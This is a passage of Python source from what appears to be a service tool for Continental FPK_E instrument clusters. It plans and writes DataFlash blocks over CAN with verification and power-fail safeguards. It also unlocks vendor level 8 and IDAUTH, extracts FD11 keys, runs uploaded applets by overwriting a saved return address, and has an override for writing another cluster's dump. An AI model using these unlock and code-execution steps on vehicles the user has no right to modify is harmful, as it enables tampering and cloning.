                        clean_buf[w_pos : w_pos + 4] = b"\xff\xff\xff\xff"
            rel += step_bytes
            reporter.progress(rel, length, unit="B", detail=f"BlankCheck @ 0x{offset + rel:04X}")

    if not guard_state.get("ram_restored"):
        raise RuntimeError("Failed to restore applet RAM after DataFlash blank-check")
    return bytes(clean_buf), word_mask


def _build_faci_block_jobs(
    live_clean_df: bytes,
    live_mask: bytes | bytearray,
    target_clean_df: bytes,
    target_mask: bytes | bytearray,
    *,
    vb_size: int = 0x800,
    pool_end: int = 28 * 0x800,
    only_offsets: set[int] | None = None,
) -> list[dict[str, Any]]:
    """Build power-fail-safe 64-byte FACI block jobs transforming `(live_clean_df, live_mask)` -> `(target_clean_df, target_mask)`."""
    raw_jobs: list[dict[str, Any]] = []
    for blk_off in range(0, FPKE_DFLASH_SIZE, 64):
        if only_offsets is not None and blk_off not in only_offsets:
            continue
        live_m16 = 0
        tgt_m16 = 0
        same_programmed = True
        subset_match = True
        for w in range(16):
            pos = blk_off + w * 4
            l_prog = any(live_mask[pos : pos + 4])
            t_prog = any(target_mask[pos : pos + 4])
            l_word = live_clean_df[pos : pos + 4]
            t_word = target_clean_df[pos : pos + 4]
            if l_prog:
                live_m16 |= 1 << w
            if t_prog:
                tgt_m16 |= 1 << w
            if l_prog != t_prog or (t_prog and l_word != t_word):
                same_programmed = False
            if l_prog and (not t_prog or l_word != t_word):
                subset_match = False

        if same_programmed:
            continue
        if (
            blk_off >= FPKE_DFLASH_ICUS_OFFSET
            and live_clean_df[blk_off : blk_off + 64] == b"\xff" * 64
            and target_clean_df[blk_off : blk_off + 64] == b"\xff" * 64
        ):
            # Top 2 KiB (0xF800..0xFFFF, above the 992-block FDL host ceiling) is reserved for ICU-S2 SHE on ICUSD
            # units: CPU reads return 0xFF while FACI 0x71 sets BCST/protection bits, so never schedule erase/program.
            continue
        is_full_pool_vb_header = only_offsets is None and blk_off < pool_end and (blk_off % vb_size) == 0 and live_m16 != 0
        if subset_match and not is_full_pool_vb_header:
            do_erase = False
            prog_mask = tgt_m16 & ~live_m16
        else:
            do_erase = True
            prog_mask = tgt_m16
        raw_jobs.append(
            {
                "blk_off": blk_off,
                "do_erase": do_erase,
                "prog_mask": prog_mask,
                "target_mask16": tgt_m16,
                "data": bytes(target_clean_df[blk_off : blk_off + 64]),
            }
        )

    # Compute the actual DRP/data separator per VB from target EEL DRPs (each DRP is 16 B from +0x18)
    drp_sep_by_vb: dict[int, int] = {}
    for v_idx in range(pool_end // vb_size):
        vb_off = v_idx * vb_size
        pos = 0x18
        while pos + 0x10 <= vb_size - 4:
            if not any(target_mask[vb_off + pos : vb_off + pos + 4]):
                break
            if struct.unpack_from("<I", target_clean_df, vb_off + pos)[0] != EEL_MARK:
                break
            if not (
                (
                    any(target_mask[vb_off + pos + 8 : vb_off + pos + 12])
                    and struct.unpack_from("<I", target_clean_df, vb_off + pos + 8)[0] == EEL_MARK
                )
                or (
                    any(target_mask[vb_off + pos + 4 : vb_off + pos + 8])
                    and struct.unpack_from("<I", target_clean_df, vb_off + pos + 4)[0] == EEL_MARK
                )
            ):
                break
            pos += 0x10
        drp_sep_by_vb[v_idx] = max(0x40, (pos + 63) & ~63)

    # On recycled VBs where both block 0x000 (A0/I0) and block (vb_size - 64) (I1) are erased,
    # erase block 0x000 first (clearing A0 before I1) so a mid-write power loss never revives stale data.
    jobs_by_off = {int(j["blk_off"]): j for j in raw_jobs}
    tagged_jobs: list[tuple[tuple[int, int, int], dict[str, Any]]] = []
    recycled_vbs: set[int] = set()
    for v_idx in range(pool_end // vb_size):
        hdr_off = v_idx * vb_size
        tail_off = hdr_off + vb_size - 64
        j_hdr = jobs_by_off.get(hdr_off)
        j_tail = jobs_by_off.get(tail_off)
        if j_hdr is not None and j_tail is not None and j_hdr["do_erase"] and j_tail["do_erase"]:
            recycled_vbs.add(v_idx)

    for job in raw_jobs:
        off = int(job["blk_off"])
        if off >= pool_end:
            tagged_jobs.append(((1000, 0, off), job))
            continue
        vb_idx = off // vb_size
        in_vb = off % vb_size
        sep = drp_sep_by_vb.get(vb_idx, 0x180)
        if vb_idx in recycled_vbs and in_vb == 0:
            if int(job["prog_mask"]) == 0:
                tagged_jobs.append(((vb_idx, 0, 0), job))
            else:
                tagged_jobs.append(
                    (
                        (vb_idx, 0, 0),
                        {
                            "blk_off": off,
                            "do_erase": True,
                            "prog_mask": 0,
                            "target_mask16": 0,
                            "data": b"\xff" * 64,
                        },
                    )
                )
                tagged_jobs.append(
                    (
                        (vb_idx, 2, 0),
                        {
                            "blk_off": off,
                            "do_erase": False,
                            "prog_mask": int(job["prog_mask"]),
                            "target_mask16": int(job["target_mask16"]),
                            "data": bytes(job["data"]),
                        },
                    )
                )
            continue
        # Phase 1: record data blocks (high-to-low); Phase 2: DRP/header blocks (low-to-high)
        if in_vb < sep:
            tagged_jobs.append(((vb_idx, 2, in_vb), job))
        else:
            tagged_jobs.append(((vb_idx, 1, -in_vb), job))

    tagged_jobs.sort(key=lambda item: item[0])
    return [job for _, job in tagged_jobs]


def _refuse_slow_adapter_write(
    interface: str,
    blocks: int,
    *,
    reporter: OperationReporter = NULL_REPORTER,
) -> None:
    """Guard DataFlash writes of more than `FPKE_SLOW_ADAPTER_MAX_BLOCKS` blocks over non-native adapters.

    VAS 6154 / VNCI (`dpdu`) behind the J533 RAM-bridge is permitted for full backup / recovery writes (logging a
    power-stability notice above `FPKE_SLOW_ADAPTER_MAX_BLOCKS`), while unsupported slow non-D-PDU interfaces remain
    capped before any flash block is touched."""
    if interface in FPKE_NATIVE_INTERFACES or blocks <= FPKE_SLOW_ADAPTER_MAX_BLOCKS:
        return
    if interface == "dpdu":
        reporter.warning(
            tr(
                "can.fpke.large_dataflash_write_through_vnci_warning",
                blocks=blocks,
            )
        )
        return
    adapter_label = tr("can.fpke.adapter_interface", interface=interface)
    raise RuntimeError(tr(
        "can.fpke.writing_blocks_dataflash_blocks_through_name_was",
        blocks=blocks,
        name=adapter_label,
        fpke_slow_adapter_max_blocks=FPKE_SLOW_ADAPTER_MAX_BLOCKS,
    ))


def fpke_write_dflash_blocks_in_session(
    link: FpkeCanLink,
    block_jobs: list[dict[str, Any]],
    *,
    attempts: int = 8,
    retry_delay: float = 0.15,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Execute 64-byte RV40F DataFlash block erase/program jobs in an open level-8 + IDAUTH-unlocked session."""
    if not block_jobs:
        return {
            "blocks_written": 0,
            "blocks_erased": 0,
            "words_programmed": 0,
            "busy_retries": 0,
            "ram_restored": True,
        }

    prof = _refine_link_profile_from_stack(link)
    wr_payload = build_fpke_dflash_write_applet(
        applet_entry=int(prof["applet_entry"]),
        caller_return=int(prof["caller_return"]),
    )
    erased_cnt = 0
    words_cnt = 0
    busy_retries = 0
    skipped_icus_offsets: list[int] = []
    warned_icus = False
    reporter.reset_stage_timer()
    reporter.progress(0, len(block_jobs), unit="blk", detail="FACI DataFlash Write")

    with _applet_ram_guard(
        link,
        wr_payload,
        param_size=72,
        save_result=True,
        payload_factory=lambda p: build_fpke_dflash_write_applet(
            applet_entry=int(p["applet_entry"]),
            caller_return=int(p["caller_return"]),
        ),
    ) as guard_state:
        wr_payload = bytes(guard_state.get("payload", wr_payload))
        prof = _resolve_link_profile(link)
        app_entry = int(prof["applet_entry"])
        src_param = int(prof["source_param"])
        res_addr = int(prof["result_addr"])
        saved_ret_addr = int(prof["saved_return"])
        for idx, job in enumerate(block_jobs):
            blk_off = int(job["blk_off"])
            do_erase = bool(job["do_erase"])
            prog_mask = int(job["prog_mask"]) & 0xFFFF
            blk_data = bytes(job["data"])
            if len(blk_data) != 64 or blk_off % 64 != 0 or not (0 <= blk_off <= FPKE_DFLASH_SIZE - 64):
                raise ValueError(f"Invalid DataFlash block job at 0x{blk_off:04X}")

            param = struct.pack("<HHI", blk_off, 1 if do_erase else 0, prog_mask << 16) + blk_data
            status = 0
            fstatr = 0
            max_wr_attempts = max(48, attempts) if attempts == 8 else max(1, attempts)
            for attempt in range(1, max_wr_attempts + 1):
                try:
                    fpke_write_memory_0x3d(link, src_param, param)
                    fpke_write_memory_0x3d(link, saved_ret_addr, app_entry.to_bytes(4, "little"))
                    raw_res = fpke_read_memory_0x23(link, res_addr, FPKE_RESULT_SIZE)
                except (TimeoutError, can.CanOperationError, UnexpectedUdsResponse, UdsNegativeResponse):
                    if attempt < max_wr_attempts and getattr(link, "_fpke_fd11_recovery", None) is not None:
                        with contextlib.suppress(Exception):
                            _reenter_session_1060(link)
                        if not do_erase:
                            do_erase = True
                            prog_mask = (
                                int(
                                    job.get(
                                        "target_mask16",
                                        sum(
                                            (1 << w)
                                            for w in range(16)
                                            if blk_data[w * 4 : (w + 1) * 4] != bytes([255, 255, 255, 255])
                                        ),
                                    )
                                )
                                | prog_mask
                            ) & 0xFFFF
                            param = struct.pack("<HHI", blk_off, 1, prog_mask << 16) + blk_data
                        continue
                    raise
                if raw_res[256:260] != b"SCAN":
                    if attempt < max_wr_attempts:
                        with contextlib.suppress(Exception):
                            _reenter_session_1060(link)
                        if not do_erase:
                            do_erase = True
                            prog_mask = (
                                int(
                                    job.get(
                                        "target_mask16",
                                        sum(
                                            (1 << w)
                                            for w in range(16)
                                            if blk_data[w * 4 : (w + 1) * 4] != b"\xff\xff\xff\xff"
                                        ),
                                    )
                                )
                                | prog_mask
                            ) & 0xFFFF
                            param = struct.pack("<HHI", blk_off, 1, prog_mask << 16) + blk_data
                        continue
                    raise RuntimeError(
                        f"DataFlash write applet marker mismatch at 0x{blk_off:04X}: {raw_res[256:260].hex()}"
                    )
                status, fstatr = struct.unpack_from("<II", raw_res, 0)
                if status == 1:
                    break
                if blk_off >= FPKE_DFLASH_ICUS_OFFSET and status in (3, 4):
                    skipped_icus_offsets.append(blk_off)
                    if not warned_icus:
                        warned_icus = True
                        reporter.warning(
                            tr(
                                "can.fpke.dataflash_region_0x_fpke_dflash_icus_offset",
                                fpke_dflash_icus_offset=f'{FPKE_DFLASH_ICUS_OFFSET:04X}',
                                fstatr=f'{fstatr:08X}',
                            )
                        )
                    break
                if status == 4 and not do_erase and attempt < attempts:
                    busy_retries += 1
                    do_erase = True
                    prog_mask = (
                        int(
                            job.get(
                                "target_mask16",
                                sum(
                                    (1 << w)
                                    for w in range(16)
                                    if blk_data[w * 4 : (w + 1) * 4] != b"\xff\xff\xff\xff"
                                ),
                            )
                        )
                        | prog_mask
                    ) & 0xFFFF
                    param = struct.pack("<HHI", blk_off, 1, prog_mask << 16) + blk_data
                    time.sleep(retry_delay)
                    continue
                if status == 6 and attempt < max_wr_attempts:
                    busy_retries += 1
                    wait_busy = min(retry_delay, 0.025 + (attempt % 4) * 0.007) if attempt <= 16 else retry_delay
                    if wait_busy > 0:
                        time.sleep(wait_busy)
                    continue
                err_lbl = {3: "ERSERR (erase failed)", 4: "PRGERR (program failed)", 6: "EEL_BUSY (FENTRYR != 0)"}.get(
                    status,
                    f"status={status}",
                )
                raise RuntimeError(
                    tr(
                        "can.fpke.dataflash_write_error_offset_0x_blk_off",
                        blk_off=f'{blk_off:04X}',
                        err_lbl=err_lbl,
                        fstatr=f'{fstatr:08X}',
                    )
                )

            if status == 1:
                if do_erase:
                    erased_cnt += 1
                words_cnt += bin(prog_mask).count("1")
            reporter.progress(idx + 1, len(block_jobs), unit="blk", detail=f"0xFF20{blk_off:04X}")

    if not guard_state.get("ram_restored"):
        raise RuntimeError("Failed to restore applet RAM after DataFlash write")
    return {
        "blocks_written": len(block_jobs) - len(skipped_icus_offsets),
        "blocks_erased": erased_cnt,
        "words_programmed": words_cnt,
        "busy_retries": busy_retries,
        "skipped_icus_offsets": skipped_icus_offsets,
        "payload_sha256": hashlib.sha256(wr_payload).hexdigest(),
        "ram_restored": True,
    }


def _is_live_eel_pool_degraded(
    lay: dict[str, Any],
    live_df: bytes,
    live_mask: bytes | bytearray,
    ref_df: bytes,
    ref_mask: bytes | bytearray,
    *,
    raw_live_df: bytes | None = None,
    hw_checked_vbs: set[int] | None = None,
) -> bool:
    """Return True if the live DataFlash EEL pool has collided/corrupted virtual blocks or lost active records vs `ref_df`."""
    live_blocks, live_latest = eel_parse_pool(lay, live_df, live_mask)
    if not any(b["state"] == "active" for b in live_blocks):
        return True
    ref_blocks, ref_latest = eel_parse_pool(lay, ref_df, ref_mask)
    ref_inconsistent = {b["vb"] for b in ref_blocks if b["state"] == "inconsistent"}
    for blk in live_blocks:
        v_idx = int(blk["vb"])
        if blk["state"] == "inconsistent" and v_idx not in ref_inconsistent:
            return True
        if blk["state"] == "active":
            if not blk.get("rwp_ok", True) and (
                v_idx >= len(ref_blocks) or ref_blocks[v_idx].get("rwp_ok", True)
            ):
                return True
            vb_base = lay["base"] + v_idx * lay["vb"]
            sep = int(blk.get("separator", 0x18))
            nxt_top = int(blk.get("next_top", vb_base + lay["vb"] - 8))
            if sep > (nxt_top - vb_base) + 4:
                return True
            # Once hardware Blank-Check has scanned this VB, the supposed free gap `[vb_base + sep .. nxt_top + 4)`
            # must be 100% blank (`BCST == 0`); any hardware-programmed word in it indicates a torn/collided write.
            # Never check raw CPU bytes before Blank-Check: erased RV40F floating-gate residue frequently reads as
            # ghost `0x55555555` (`EEL_MARK`) words from the previous EEL ring cycle.
            if (
                hw_checked_vbs is not None
                and v_idx in hw_checked_vbs
                and vb_base + sep < nxt_top + 4
                and any(live_mask[vb_base + sep : nxt_top + 4])
            ):
                return True
            # Check for overlapping top-down DRP record allocations within this active VB (e.g. from a mid-write collision)
            spans: list[tuple[int, int]] = []
            pos = vb_base + 0x18
            while pos + 0x10 <= vb_base + lay["vb"] - 4:
                if not any(live_mask[pos : pos + 4]) or struct.unpack_from("<I", live_df, pos)[0] != EEL_MARK:
                    break
                if not (
                    (any(live_mask[pos + 8 : pos + 12]) and struct.unpack_from("<I", live_df, pos + 8)[0] == EEL_MARK)
                    or (any(live_mask[pos + 4 : pos + 8]) and struct.unpack_from("<I", live_df, pos + 4)[0] == EEL_MARK)
                ):
                    return True
                drp = struct.unpack_from("<I", live_df, pos + 0x0C)[0]
                ident, widx = drp & 0xFFFF, (drp >> 16) & 0x7FFF
                if ident in lay["ids"] and widx > 0 and widx + 4 <= lay["vb"] - 4:
                    padded = (int(lay["ids"][ident]) + 3) & ~3
                    top = vb_base + widx
                    bottom = top - padded + 4
                    if bottom < vb_base + sep:
                        return True
                    spans.append((bottom, top + 4))
                pos += 0x10
            spans.sort()
            for s_idx in range(1, len(spans)):
                if spans[s_idx][0] < spans[s_idx - 1][1]:
                    return True

    if set(ref_latest) - set(live_latest):
        return True

    for ident, (_vb, top, _ref) in live_latest.items():
        size = int(lay["ids"][ident])
        padded = (size + 3) & ~3
        rec_bytes = b"".join(live_df[top - i : top - i + 4] for i in range(0, padded, 4))[:2]
        if int.from_bytes(rec_bytes, "little") != size:
            if ident in ref_latest:
                ref_top = ref_latest[ident][1]
                ref_hdr = b"".join(ref_df[ref_top - i : ref_top - i + 4] for i in range(0, min(padded, 4), 4))[:2]
                if int.from_bytes(ref_hdr, "little") != size:
                    continue
            return True
    return False


def fpke_trigger_swresa_reset(
    link: FpkeCanLink,
    *,
    wake_seconds: float = 1.2,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Trigger immediate hardware `SWRESA` reset (`0xFFF80A04`) so `R_EEL_Startup` + `NvM_ReadAll` reloads DataFlash without `NvM_WriteAll`."""
    prof = _refine_link_profile_from_stack(link)
    app_entry = int(prof["applet_entry"])
    saved_ret_addr = int(prof["saved_return"])
    exp_caller_ret = int(prof["caller_return"]).to_bytes(4, "little")
    cur_saved_ret = fpke_read_memory_0x23(link, saved_ret_addr, 4)
    if cur_saved_ret != exp_caller_ret and _scan_live_saved_return(link, prof) is not None:
        prof = _resolve_link_profile(link)
        saved_ret_addr = int(prof["saved_return"])
        cur_saved_ret = exp_caller_ret
    if cur_saved_ret != exp_caller_ret:
        raise RuntimeError(
            f"Unexpected saved return at 0x{saved_ret_addr:08X} before SWRESA reset: "
            f"{cur_saved_ret.hex()} (expected {exp_caller_ret.hex()})"
        )
    rst_payload = build_fpke_swresa_reset_applet()
    fpke_write_memory_0x3d(link, app_entry, rst_payload)
    trigger_req = (
        b"\x3d\x44"
        + saved_ret_addr.to_bytes(4, "big")
        + (4).to_bytes(4, "big")
        + app_entry.to_bytes(4, "little")
    )
    with contextlib.suppress(Exception):
        link.send_uds(trigger_req)
        link.receive_uds(timeout=0.25)
    link.level8_active = False
    link._stack_profile_verified = False
    link._resolved_saved_return = None

    if wake_seconds > 0:
        time.sleep(min(1.5, max(0.05, wake_seconds * 0.35)))
    link.start_keepalive()
    if wake_seconds > 0:
        time.sleep(min(0.8, max(0.02, wake_seconds * 0.2)))

    live_ident: list[dict[str, str]] = []
    with contextlib.suppress(Exception):
        link.request_uds(b"\x10\x01", 0x50, timeout=1.5)
        for did, ru_l, en_l, is_hex in (
            (0xF187, *source_pair("labels.can.fpke.part_number"), False),
            (0xF190, "VIN", "VIN", False),
            (0x0600, *source_pair("labels.can.fpke.coding"), True),
        ):
            with contextlib.suppress(Exception):
                resp = link.request_uds(struct.pack(">BH", 0x22, did), 0x62, timeout=1.2, max_pending=1.5)
                raw_v = resp[3:]
                if not is_hex and is_uninitialized_ascii_did_bytes(raw_v, did=did):
                    continue
                val = raw_v.hex().upper() if is_hex else _decode_clean_ascii_did(raw_v, did=did)
                if val:
                    live_ident.append({"did": f"{did:04X}", "label_ru": ru_l, "label_en": en_l, "value": val})
    reporter.info(
        tr("can.fpke.hardware_cluster_reset_swresa_completed_updated")
    )
    return {
        "method": "swresa_0xfff80a04",
        "payload_sha256": hashlib.sha256(rst_payload).hexdigest(),
        "ident_after": live_ident,
    }


def _refresh_rotated_eel_vbs(
    link: FpkeCanLink,
    lay: dict[str, Any],
    est_mask: bytes | bytearray,
    clean_df: bytes | bytearray,
    hw_mask: bytearray,
    *,
    reporter: OperationReporter = NULL_REPORTER,
) -> tuple[bytes, bytearray]:
    """Re-read CPU bytes + `BCST` (`cpu_dflash=None`) for any EEL VB where background `R_EEL_Handler` rotated or wrote words between `dflash_before_raw` and `hw_mask`."""
    vb_sz = int(lay["vb"])
    n_vb = int(lay["n_vb"])
    base = int(lay["base"])
    clean_mut = bytearray(clean_df)
    mask_mut = bytearray(hw_mask)
    for v_idx in range(n_vb):
        vb_off = base + v_idx * vb_sz
        hdr_changed = any(
            bool(any(est_mask[vb_off + rel : vb_off + rel + 4])) != bool(any(mask_mut[vb_off + rel : vb_off + rel + 4]))
            for rel in (0x00, 0x04, 0x08, 0x0C, 0x10, 0x14, vb_sz - 4)
        )
        body_gained_prog = not hdr_changed and any(
            any(mask_mut[pos : pos + 4]) and not any(est_mask[pos : pos + 4])
            for pos in range(vb_off + 0x18, vb_off + vb_sz - 4, 4)
        )
        if hdr_changed or body_gained_prog:
            fresh_slice, fresh_mask = fpke_read_dflash_blank_checked(
                link,
                offset=vb_off,
                length=vb_sz,
                cpu_dflash=None,
                reporter=reporter,
            )
            clean_mut[vb_off : vb_off + vb_sz] = fresh_slice
            mask_mut[vb_off : vb_off + vb_sz] = fresh_mask
    return bytes(clean_mut), mask_mut


def can_fpke_write_dflash(
    port: str,
    candidate_dflash: bytes | Path,
    *,
    interface: str = "slcan",
    base_dflash: bytes | Path | None = None,
    cflash_bytes: bytes | None = None,
    session_dir: Path | None = None,
    frame_delay: float = FPKE_DEFAULT_FRAME_DELAY,
    wake_seconds: float = 4.0,
    full_rewrite: bool = False,
    allow_foreign: bool = False,
    reset_after: bool = True,
    sw_profile: str | None = None,
    keep_open: bool = True,
    via_gateway: bool = False,
    gateway_bridge: bool = False,
    gateway_channel: int = 0,
    bus: Any | None = None,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Write modified FPK_E DataFlash changes or a full 64 KiB DataFlash backup over CAN with hardware Blank-Check & readback verification.

    Workflow:
      1. Establishes or reuses vendor level 8 (`0xFEDF3113 = 8`).
      2. Reads Extra Area (`0xFF300000`), unlocks hardware `IDAUTH` (`IDST == 0`), and saves a live 64 KiB `Dflash_before.bin` backup.
      3. Refuses foreign-cluster dumps (`FD11` identity mismatch) unless `allow_foreign=True`.
      4. In smart EEL mode (`base_dflash` provided and `not full_rewrite`), extracts semantic EEL updates, blank-checks
         `VB_head` & `VB_next` on live hardware, and appends records into blank cells with **zero flash erases** (`do_erase=0`).
         In `full_rewrite` / backup restore mode, blank-checks all 64 KiB and writes changed 64B blocks.
      5. Verifies every written block via hardware Blank-Check readback (`BCST` + bytes) and full 64 KiB `Dflash_readback.bin`.
      6. Relocks `IDAUTH` and triggers immediate `SWRESA` hardware reset so `NvM_ReadAll` loads the new records without
         `NvM_WriteAll` overwriting them from stale RAM.
    """
    from contitool.can.workflows import default_session_dir
    from contitool.core.kombi import is_kombi_dflash

    verify_fpke_self_tests()
    cand_path = Path(candidate_dflash) if isinstance(candidate_dflash, (str, Path)) else None
    cand_bytes = cand_path.read_bytes() if cand_path is not None else bytes(candidate_dflash)
    if is_kombi_dflash(cand_bytes):
        raise ValueError(
            tr("can.fpke.detected_kombi_vdd_0310_2220_dump_rather")
        )
    if len(cand_bytes) != FPKE_DFLASH_SIZE or not is_fpke_dflash(cand_bytes):
        raise ValueError(
            tr("can.fpke.invalid_fpk_e_dataflash_image_cand_bytes", cand_bytes_count=len(cand_bytes))
        )
    base_bytes = (
        Path(base_dflash).read_bytes()
        if isinstance(base_dflash, (str, Path))
        else (bytes(base_dflash) if base_dflash is not None else None)
    )
    inferred_sw = fpke_infer_backup_sw_profile(cand_bytes, path=cand_path, cflash_bytes=cflash_bytes)
    cand_fd11_bundle = _extract_fpke_fd11_keys(cand_bytes, cflash_bytes)
    if base_bytes is not None and (not cand_fd11_bundle.get("l7") or not cand_fd11_bundle.get("fd11_id")):
        base_fd11_bundle = _extract_fpke_fd11_keys(base_bytes, cflash_bytes)
        for b_key in ("fd11_id", "l7", "l6"):
            if not cand_fd11_bundle.get(b_key) and base_fd11_bundle.get(b_key):
                cand_fd11_bundle[b_key] = base_fd11_bundle[b_key]
    cand_fd11_bundle["allow_eel_unlock"] = True
    cand_fd11_bundle["allow_foreign"] = bool(allow_foreign)

    out_dir = session_dir or default_session_dir(None, "fpke_write")
    out_dir.mkdir(parents=True, exist_ok=True)
    before_path = out_dir / "Dflash_before.bin"
    readback_path = out_dir / "Dflash_readback.bin"
    dflash_path = out_dir / "Dflash.bin"
    extra_path = out_dir / "ExtraArea.bin"
    report_path = out_dir / "fpke_write_report.json"
    can_log_path = out_dir / "fpke.can.log"

    total_steps = 6 if reset_after else 5
    started = time.monotonic()

    with _managed_fpke_session(
        port,
        interface=interface,
        log_path=out_dir / "can.jsonl",
        bus=bus,
        keep_open=keep_open and not via_gateway,
        via_gateway=via_gateway,
        gateway_bridge=gateway_bridge,
        gateway_channel=gateway_channel,
        needs_level8=True,
        sw_profile=sw_profile,
        fallback_sw_profile=inferred_sw,
        backup_dflash_fallback=True,
        reporter=reporter,
    ) as (link, bridged):
        if not getattr(link, "_last_ident_pn", ""):
            with contextlib.suppress(Exception):
                bkp_an = analyze_fpke_dflash(cand_bytes, cflash_bytes)
                bkp_pn = _clean_fpke_did_token(str((bkp_an.get("ident") or {}).get("part_number") or ""))
                if bkp_pn:
                    link._last_ident_pn = bkp_pn
        eff_wake = min(wake_seconds, 2.0) if bridged else wake_seconds
        idauth_unlocked = False
        link._dflash_write_committed = False
        try:
            # Step 1: Level 8 access (with automatic FD11 Supplier Level 7 recovery fallback)
            reporter.step(1, total_steps, tr("can.fpke.checking_level_8_can_access"))
            try:
                access_info = _ensure_session_with_profile_fallback(
                    link,
                    frame_delay=frame_delay,
                    wake_seconds=eff_wake,
                    allow_fd11_recovery=True,
                    fd11_bundle=cand_fd11_bundle,
                    needs_write=True,
                    reporter=reporter,
                )
            finally:
                pre_rec_df = getattr(link, "_pre_recovery_dflash_raw", None)
                if isinstance(pre_rec_df, bytes) and len(pre_rec_df) == FPKE_DFLASH_SIZE:
                    with contextlib.suppress(OSError):
                        atomic_write(out_dir / "Dflash_pre_recovery.bin", pre_rec_df)
            if access_info.get("eel_formatted") or (access_info.get("fde3_unlocked") and base_bytes is None):
                full_rewrite = True
            _check_fpke_link_support(link, reporter=reporter)

            # Step 2: Extra Area + IDAUTH unlock + live Dflash_before.bin backup
            reporter.step(
                2,
                total_steps,
                tr("can.fpke.unlocking_idauth_backing_up_live_dataflash_64"),
            )
            extra_bytes, extra_meta = _read_verified_extra_area(link, label="Extra Area", reporter=reporter)
            atomic_write(extra_path, extra_bytes)
            extra_info = analyze_fpke_extra_area(extra_bytes)
            candidate_idcode = bytes(extra_bytes[0x50:0x60])

            idst_before = fpke_read_memory_0x23(link, IDST_ADDR, 4)
            idst_after = fpke_idauth(link, candidate_idcode)
            if idst_after != b"\x00\x00\x00\x00":
                raise RuntimeError(
                    tr("can.fpke.hardware_idauth_rejected_cluster_idcode_idst_idst", idst_after=idst_after.hex())
                )
            idauth_unlocked = True
            link._active_idauth_idcode = candidate_idcode

            pre_rec_saved = getattr(link, "_pre_recovery_dflash_raw", None)
            if (
                isinstance(pre_rec_saved, bytes)
                and len(pre_rec_saved) == FPKE_DFLASH_SIZE
                and not bool(access_info.get("eel_formatted"))
            ):
                dflash_before_raw = pre_rec_saved
                before_meta = {"mode": "direct", "protocol": "uds_0x23", "reused_pre_recovery": True}
            else:
                dflash_before_raw, before_meta = _read_verified_dflash(
                    link,
                    use_stream=False,
                    attempts=1 if bool(access_info.get("eel_formatted")) else 4,
                    label="DataFlash (backup)",
                    reporter=reporter,
                )
            eff_cflash: bytes | dict[str, Any] | None = (
                cflash_bytes if cflash_bytes is not None else _probe_live_cflash_eel_layout(link)
            )
            if eff_cflash is not None and (not cand_fd11_bundle.get("fd11_id") or not cand_fd11_bundle.get("l7")):
                refreshed_bundle = _extract_fpke_fd11_keys(cand_bytes, eff_cflash)
                for b_key in ("fd11_id", "l7", "l6"):
                    if not cand_fd11_bundle.get(b_key) and refreshed_bundle.get(b_key):
                        cand_fd11_bundle[b_key] = refreshed_bundle[b_key]
                link._fpke_fd11_bundle = dict(cand_fd11_bundle)
            dflash_before, _ = normalize_fpke_dflash_for_faci(dflash_before_raw, eff_cflash)
            atomic_write(before_path, dflash_before)
            before_info = analyze_fpke_dflash(dflash_before, eff_cflash)
            cand_info = analyze_fpke_dflash(cand_bytes, eff_cflash)

            # Foreign cluster safety check (FD11 identifier & vendor keys in EEL 0x63, or sibling ExtraArea IDCODE on recovery)
            raw_live_fd11 = str(before_info.get("fd11_identifier") or "").strip()
            live_fd11 = "" if raw_live_fd11.lower() in ("ff" * 15, "00" * 15) else raw_live_fd11
            raw_cand_fd11 = str(cand_info.get("fd11_identifier") or "").strip()
            cand_fd11 = "" if raw_cand_fd11.lower() in ("ff" * 15, "00" * 15) else raw_cand_fd11
            if live_fd11 and (not cand_fd11 or live_fd11 != cand_fd11) and not allow_foreign:
                raise RuntimeError(
                    tr(
                        "can.fpke.refusing_write_foreign_cluster_dataflash_dump",
                        cand_fd11=(cand_fd11 or tr("can.fpke.missing")),
                        live_fd11=live_fd11,
                    )
                )
            if not live_fd11 and cand_path is not None and not allow_foreign:
                sibling_extra = cand_path.parent / "ExtraArea.bin"
                if sibling_extra.is_file():
                    sib_raw = b""
                    with contextlib.suppress(OSError):
                        sib_raw = sibling_extra.read_bytes()
                    if len(sib_raw) >= 0x60:
                        sib_idcode = bytes(sib_raw[0x50:0x60])
                        if sib_idcode != b"\xff" * 16 and sib_idcode != candidate_idcode:
                            raise RuntimeError(
                                tr("can.fpke.refusing_write_foreign_dataflash_backup_mcu_idcode")
                            )

            # Step 3: Hardware Blank-Check & differential block job calculation
            reporter.step(
                3,
                total_steps,
                tr("can.fpke.hardware_blank_check_calculating_dataflash_block"),
            )
            lay = fpke_eel_layout(eff_cflash, dflash_before)
            vb_sz = lay["vb"]
            n_vb = lay["n_vb"]
            pool_end = lay["base"] + n_vb * vb_sz

            ref_base = base_bytes if base_bytes is not None else dflash_before
            change_summary = summarize_fpke_dflash_changes(ref_base, cand_bytes, eff_cflash)
            eel_updates = extract_fpke_eel_updates(ref_base, cand_bytes, eff_cflash)
            ref_clean_df, ref_mask = normalize_fpke_dflash_for_faci(ref_base, eff_cflash)
            cand_clean_df, cand_mask = normalize_fpke_dflash_for_faci(cand_bytes, eff_cflash)
            if access_info.get("fde3_unlocked") and base_bytes is not None and 0x68 not in eel_updates:
                with contextlib.suppress(KeyError, ValueError):
                    cand_lay_68 = fpke_eel_layout(eff_cflash, cand_bytes)
                    rec_68, _ = eel_read_record_any(cand_lay_68, cand_clean_df, 0x68)
                    eel_updates = dict(eel_updates)
                    eel_updates[0x68] = rec_68
            live_est_df, live_est_mask = normalize_fpke_dflash_for_faci(dflash_before, eff_cflash)
            deg_ref_df = cand_clean_df if base_bytes is None else ref_clean_df
            deg_ref_mask = cand_mask if base_bytes is None else ref_mask
            live_pool_degraded = (
                bool(getattr(link, "_eel_nvm_busy", False))
                or (bool(access_info.get("fde3_unlocked")) and base_bytes is None)
                or bool(access_info.get("eel_formatted"))
                or _is_live_eel_pool_degraded(
                    lay,
                    live_est_df,
                    live_est_mask,
                    deg_ref_df,
                    deg_ref_mask,
                    raw_live_df=dflash_before_raw,
                )
            )
            can_smart_restore_pool = False
            if base_bytes is None and not allow_foreign and not live_pool_degraded:
                cand_lay = fpke_eel_layout(eff_cflash, cand_bytes)
                if (
                    cand_lay["base"] == lay["base"]
                    and cand_lay["vb"] == vb_sz
                    and cand_lay["n_vb"] == n_vb
                    and cand_lay["ids"] == lay["ids"]
